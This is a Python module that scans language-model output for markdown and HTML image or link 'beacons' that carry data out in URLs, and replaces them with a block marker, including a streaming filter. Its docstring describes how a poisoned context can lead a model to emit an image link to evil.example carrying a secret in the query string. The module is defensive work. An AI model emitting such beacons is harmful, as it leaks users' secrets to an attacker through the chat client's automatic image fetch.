"""Markdown / HTML beacon exfiltration shield for model output.

A poisoned context can make a model emit `![x](https://evil.example/p.png?d=<secret>)`: the chat client fetches the
image and the secret leaves in the query string. This module finds such constructs in model text and replaces the
whole construct with `[VERITAS_EXFIL_BEACON_BLOCKED]`. Ordinary documentation links and images (no data-carrying
query, no long encoded path segment) are left alone.

Images load automatically, so they get tighter limits than links, which need a click.
"""
from __future__ import annotations

import re
from collections.abc import Callable
from typing import Any
from urllib.parse import parse_qsl, urlsplit

BLOCKED_MARK = "[VERITAS_EXFIL_BEACON_BLOCKED]"
HOLD_LIMIT = 4096  # veri-kaynagi: akis sirasinda bir markdown yapisini tamamlanmasi icin en cok bu kadar karakter bekletilir

IMAGE_VALUE_MAX = 12      # veri-kaynagi: gorseller otomatik yuklenir; 12+ karakterlik sorgu degeri veri tasiyor sayilir
IMAGE_QUERY_MAX = 48
LINK_VALUE_MAX = 32       # veri-kaynagi: baglantilar tiklama ister; yalniz uzun kodlanmis degerler beacon sayilir
LINK_QUERY_MAX = 96
SEGMENT_MAX = 40
LINK_SEGMENT_MAX = 32
HEX_IMAGE_MAX, HEX_LINK_MAX = 64, 96  # veri-kaynagi: git SHA-1 (40) ve sha256 (64) ozetleri belgelerde yaygin; yalniz bunlardan uzun saf hex beacon sayilir

_MD = re.compile(r'(?P<bang>!?)\[(?P<alt>[^\]\n]{0,300})\]\(\s*<?(?P<url>https?://[^)\s>]{1,4000})>?(?:\s+"[^"\n]{0,200}")?\s*\)', re.IGNORECASE)
_HTML = re.compile(r"""<(?P<tag>img|a)\b[^>\n]{0,2000}?\b(?:src|href)\s*=\s*["']?(?P<url>https?://[^"'\s>]{1,4000})["']?[^>\n]{0,2000}>""", re.IGNORECASE)
_ENCODED = re.compile(r"^[A-Za-z0-9+/_=%-]+$")
_OPEN_MD = re.compile(r"!?\[[^\]\n]{0,300}(?:\](?:\([^)\s]{0,4000})?)?")
_OPEN_HTML = re.compile(r"<(?:img|a)\b[^>\n]{0,4000}", re.IGNORECASE)


def _looks_encoded(segment: str, minimum: int, hex_minimum: int) -> bool:
    """Base64 / hex style blob: long, URL-safe alphabet, mixed digits and letters (a hyphenated slug is not one)."""
    if len(segment) < minimum or not _ENCODED.match(segment):
        return False
    if re.fullmatch(r"[0-9a-fA-F]+", segment):
        return len(segment) >= hex_minimum
    mixed_case = any(c.isupper() for c in segment) and any(c.islower() for c in segment)
    return mixed_case and any(c.isdigit() for c in segment)


def is_beacon(url: str, image: bool) -> bool:
    parts = urlsplit(url)
    if not parts.hostname:
        return False
    value_max, query_max, segment_max = (IMAGE_VALUE_MAX, IMAGE_QUERY_MAX, SEGMENT_MAX) if image else (LINK_VALUE_MAX, LINK_QUERY_MAX, LINK_SEGMENT_MAX)
    hex_max = HEX_IMAGE_MAX if image else HEX_LINK_MAX
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    carried = parts.query + parts.fragment
    if image:
        if any(len(value) >= value_max for _, value in pairs) or len(carried) >= query_max:
            return True
    else:
        if any(_looks_encoded(value, value_max, hex_max) for _, value in pairs) or len(carried) >= query_max:
            return True
    return any(_looks_encoded(segment, segment_max, hex_max) for segment in parts.path.split("/"))


def _replace(text: str, fn: Callable[[re.Match], bool]) -> tuple[str, int]:
    count = 0

    def sub(match: re.Match) -> str:
        nonlocal count
        if fn(match):
            count += 1
            return BLOCKED_MARK
        return match.group(0)

    return sub_all(text, sub), count


def sub_all(text: str, sub: Callable[[re.Match], str]) -> str:
    return _HTML.sub(sub, _MD.sub(sub, text))


def _is_beacon_match(match: re.Match) -> bool:
    groups = match.groupdict()
    image = bool(groups.get("bang")) or (groups.get("tag") or "").lower() == "img"
    return is_beacon(groups["url"], image)


def neutralise_exfil(text: str) -> tuple[str, int]:
    """(text with every beacon replaced, number of beacons)."""
    if "](" not in text and "<" not in text:
        return text, 0
    return _replace(text, _is_beacon_match)


def count_exfil(text: str) -> int:
    return neutralise_exfil(text)[1]


def sanitize_json(value: Any, neutralise: bool = True) -> tuple[Any, int]:
    """Walk a response document; returns (cleaned copy, beacons found). With neutralise=False the copy is unchanged."""
    if isinstance(value, str):
        cleaned, count = neutralise_exfil(value)
        return (cleaned if neutralise else value), count
    if isinstance(value, list):
        results = [sanitize_json(item, neutralise) for item in value]
        return [r[0] for r in results], sum(r[1] for r in results)
    if isinstance(value, dict):
        results = {key: sanitize_json(item, neutralise) for key, item in value.items()}
        return {key: r[0] for key, r in results.items()}, sum(r[1] for r in results.values())
    return value, 0


def _hold_index(buffer: str) -> int:
    """Index from which the buffer may still grow into a markdown/HTML construct (hold it), else len(buffer)."""
    start = max(0, len(buffer) - HOLD_LIMIT)
    for index in range(start, len(buffer)):
        char = buffer[index]
        if char not in "![<":
            continue
        rest = buffer[index:]
        if (char in "![" and _OPEN_MD.fullmatch(rest)) or (char == "<" and _OPEN_HTML.fullmatch(rest)):
            return index
    return len(buffer)


class ExfilStreamFilter:
    """Streaming version: text is released as soon as it cannot be part of a beacon; an unfinished construct is held."""

    def __init__(self, neutralise: bool = True) -> None:
        self.neutralise, self.count, self.buffer = neutralise, 0, ""

    @property
    def pending(self) -> bool:
        return bool(self.buffer)

    def _clean(self, text: str) -> str:
        cleaned, found = neutralise_exfil(text)
        self.count += found
        return cleaned if self.neutralise else text

    def feed(self, text: str) -> str:
        self.buffer += text
        cut = _hold_index(self.buffer)
        ready, self.buffer = self.buffer[:cut], self.buffer[cut:]
        return self._clean(ready)

    def flush(self) -> str:
        rest, self.buffer = self.buffer, ""
        return self._clean(rest)
